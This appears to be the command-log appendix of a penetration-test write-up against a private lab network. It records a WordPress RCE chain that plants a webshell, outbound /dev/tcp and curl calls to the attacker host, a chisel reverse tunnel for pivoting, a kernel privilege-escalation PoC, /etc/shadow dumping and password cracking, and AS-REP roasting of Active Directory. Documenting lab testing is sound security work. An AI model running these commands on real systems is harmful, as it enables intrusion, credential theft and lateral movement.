# Appendix: Step-by-Step Command Log


## A.1: Target setup: WordPress version confirmation

```bash
sudo docker inspect wp2shell-wordpress-1 --format '{{.Config.Image}}'
# wordpress:6.9.4-php8.2-apache

docker exec -it wp2shell-wordpress-1 cat /var/www/html/wp-includes/version.php | grep wp_version
curl -s http://192.168.30.22/feed/ | grep -i generator
```

## A.2: Finding 1: WordPress RCE chain (wp2shell)

```bash
python3 script.py --target http://192.168.30.22 --command "whoami"
```
```
[*] Target: http://192.168.30.22
[1/5] route-confusion probe (CVE-2026-63030)...
[+] vulnerable (batch route confusion active)
[2/5] SQLi (CVE-2026-60137)...
[+] blind SQLi OK | db=wordpress user=wp@%
[3/5] creating administrator via oEmbed/loopback graph...
[+] admin created: sahmsec_6e43f7eb7682 / sahmsec!F3EVyMGBptJ3q6gMI9SJ
[4/5] logging in as new admin...
[5/5] uploading plugin webshell...
[+] webshell: http://192.168.30.22/wp-content/plugins/xp1psko/xp1psko.php?cmd=<command>
[+] command output:
www-data
```

Further commands run through the resulting webshell endpoint:
```bash
curl "http://192.168.30.22/wp-content/plugins/xp1psko/xp1psko.php?cmd=cat+/etc/passwd"
curl "http://192.168.30.22/wp-content/plugins/xp1psko/xp1psko.php?cmd=ls+/"
```

## A.3: Webshell environment discovery and backgrounding check

```bash
python3 script.py --target http://192.168.30.22 --command "which curl wget nc ncat python3 python bash sh 2>&1"
```
```
/usr/bin/curl
/usr/bin/bash
/usr/bin/sh
```

```bash
python3 script.py --target http://192.168.30.22 --command "nohup /bin/sleep 60 > /tmp/sleeptest.log 2>&1 & echo started; disown"
python3 script.py --target http://192.168.30.22 --command "ps aux | grep sleep"
```
```
www-data   125  0.0  0.0   2580  1060 ?   S   15:50   0:00 /bin/sleep 60
```
Confirms a backgrounded process launched through the webshell persists across
separate HTTP requests, necessary before launching chisel the same way.

Raw TCP egress confirmed via bash's `/dev/tcp` (no `ping`/`nc` available in the
webshell environment):
```bash
python3 script.py --target http://192.168.30.22 --command "nohup /usr/bin/bash -c 'echo pivot-test > /dev/tcp/192.168.100.10/4444' > /tmp/tcptest.log 2>&1 &"
```
On Kali:
```bash
nc -lvp 4444
# listening on [any] 4444 ...
# connect to [192.168.100.10] from (UNKNOWN) [192.168.30.22] 37900
# pivot-test
```

## A.4: Finding 2: Copy Fail kernel privilege escalation (CVE-2026-31431)

Kernel version check:
```bash
uname -r
# 5.15.0-177-generic
```

Ubuntu advisory fixed version comparison (fetched directly from the vendor):
```bash
curl -s https://changelogs.ubuntu.com/changelogs/pool/main/l/linux/linux_5.15.0-179.189/changelog
```
Confirms the `algif_aead` fix lines for CVE-2026-31431 present in `5.15.0-179.189`,
absent from the running `5.15.0-177-generic`.

Run locally (not through the webshell: see Finding 2 note on locality):
```bash
python3 copyfail_poc.py
# ...
id
# uid=0(root) gid=0(root) groups=0(root)
```

## A.5: Finding 3: Lateral movement via chisel + proxychains

Transfer chisel to the Ubuntu host through the webshell:
```bash
# On Kali, serving the binary:
cd /usr/bin && python3 -m http.server 8000

# Through the webshell:
python3 script.py --target http://192.168.30.22 --command \
  "nohup /usr/bin/curl -o /tmp/chisel http://192.168.100.10:8000/chisel > /tmp/curl.log 2>&1 &"
python3 script.py --target http://192.168.30.22 --command "ls -la /tmp/chisel; file /tmp/chisel"
```
```
-rw-r--r-- 1 www-data www-data 10898264 /tmp/chisel
/tmp/chisel: ELF 64-bit LSB executable, x86-64 ...
```

Start the tunnel:
```bash
# On Kali:
chisel server -p 9000 --reverse

# Through the webshell:
python3 script.py --target http://192.168.30.22 --command \
  "chmod +x /tmp/chisel; nohup /tmp/chisel client 192.168.100.10:9000 R:socks > /tmp/chisel.log 2>&1 &"
```
```
2026/10/30 15:44:01 client: Connected (Latency 41.33ms)
```
Kali-side server log:
```
server: session#1: Open (user=- addr=192.168.30.22:60844 remotes=R:127.0.0.1:1080:socks)
server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

proxychains config (`/etc/proxychains4.conf`):
```
socks5 127.0.0.1 1080
```

**Negative control; direct access from Kali:**
```bash
ping -c 10 192.168.20.10
# 10 packets transmitted, 0 received, 100% packet loss

nc -zv -w3 192.168.20.10 445
# nc: connect to 192.168.20.10 port 445 (tcp) timed out
```

**Positive; access via the pivot:**
```bash
proxychains nc -zv -w5 192.168.20.10 445
# [proxychains] Strict chain ... 127.0.0.1:1080 ... 192.168.20.10:445 ... OK
# 192.168.20.10 445 port [tcp/microsoft-ds] succeeded!

proxychains smbclient -L //192.168.20.10/ -N
# Anonymous login successful
```

nmap through the tunnel, tuned to avoid proxy-timing false "filtered" results:
```bash
proxychains nmap -sT -Pn --max-parallelism 1 --scan-delay 1s -p 445 192.168.20.10
# PORT    STATE SERVICE
# 445/tcp open  microsoft-ds
```
(Default nmap parallelism initially returned false "filtered" results for all
ports through the proxy; resolved as a proxy/timing artifact, not a real block,
by tuning scan delay and parallelism as above.)

Firewall-side corroboration (pfSense System Logs → Firewall):
```
16:07:06  PASS   Ubuntu to Internet   192.168.30.22 -> 192.168.20.10:445
16:0x:xx  BLOCK  Default deny rule    192.168.100.10 -> 192.168.30.22:22  (repeated, Kali direct attempts)
```

## A.6: Finding 4: Credential harvesting

As root (via Finding 2):
```bash
cat /etc/shadow
# ubuntu:$6$<salt>$<hash>:19800:0:99999:7:::
```

On Kali, hash line saved to `ubuntu_shadow`:
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt ./ubuntu_shadow
```
```
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 128/128 AVX ...])
123456           (ubuntu)
1g 0:00:00:00 DONE
```

## A.7: Incident recovery: filesystem corruption

During testing, the Ubuntu VM experienced ext4 corruption on `/dev/sda2`, dropping
to an initramfs/BusyBox emergency shell (most likely from an unclean shutdown
during exploit testing).

```bash
(initramfs) fsck -y /dev/sda2
# ... fixes orphaned inodes, bitmap/count mismatches ...
(initramfs) fsck -y /dev/sda2
# clean, 0 errors
(initramfs) reboot
```

Post-recovery sanity checks:
```bash
uname -r              # confirm kernel unchanged, Copy Fail still applicable
curl -I http://192.168.30.22   # confirm WordPress still serving
```

## A.8: Active Directory exploration (investigated, not used as a primary finding)

```powershell
Get-ADDomain
# DomainName: lab.local, DomainController: WIN-SRV2025
```

AS-REP roasting (no credentials required) from Kali:
```bash
impacket-GetNPUsers lab.local/ -usersfile users.txt -no-pass -dc-ip 192.168.20.10
```
Hash recovered for `bobby.nata`, cracked with hashcat:
```bash
hashcat -m 18200 asrep_hash.txt rockyou.txt
# bobby.nata:nissan
```
Validated:
```bash
crackmapexec smb 192.168.20.10 -u bobby.nata -p nissan
```
Kerberoasting attempted next, but failed; no SPN-registered accounts reachable:
```bash
impacket-GetUserSPNs lab.local/bobby.nata:nissan -dc-ip 192.168.20.10
ldapsearch -x -H ldap://192.168.20.10 -D "bobby.nata@lab.local" -w nissan \
  -b "dc=lab,dc=local" "(servicePrincipalName=*)"
# no results
```
This path was not developed into a primary finding: see `docs/methodology.md`
for the reasoning (misconfiguration abuse, not a disclosed CVE).

## A.9: UBR version-check correction (methodology note)

```powershell
# Insufficient: only shows major build:
Get-ComputerInfo | Select WindowsVersion, OsBuildNumber
# OsBuildNumber: 26100   <- looked vulnerable to CVE-2026-41089

# Correct: full build + revision:
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion" | Select CurrentBuildNumber, UBR
# CurrentBuildNumber: 26100   UBR: 32230
```
`26100.32230` is well above the vulnerable threshold (`26100.8457`); the server
was already patched. Recorded as a methodology lesson: always check the full
build/UBR, not just the major build number.
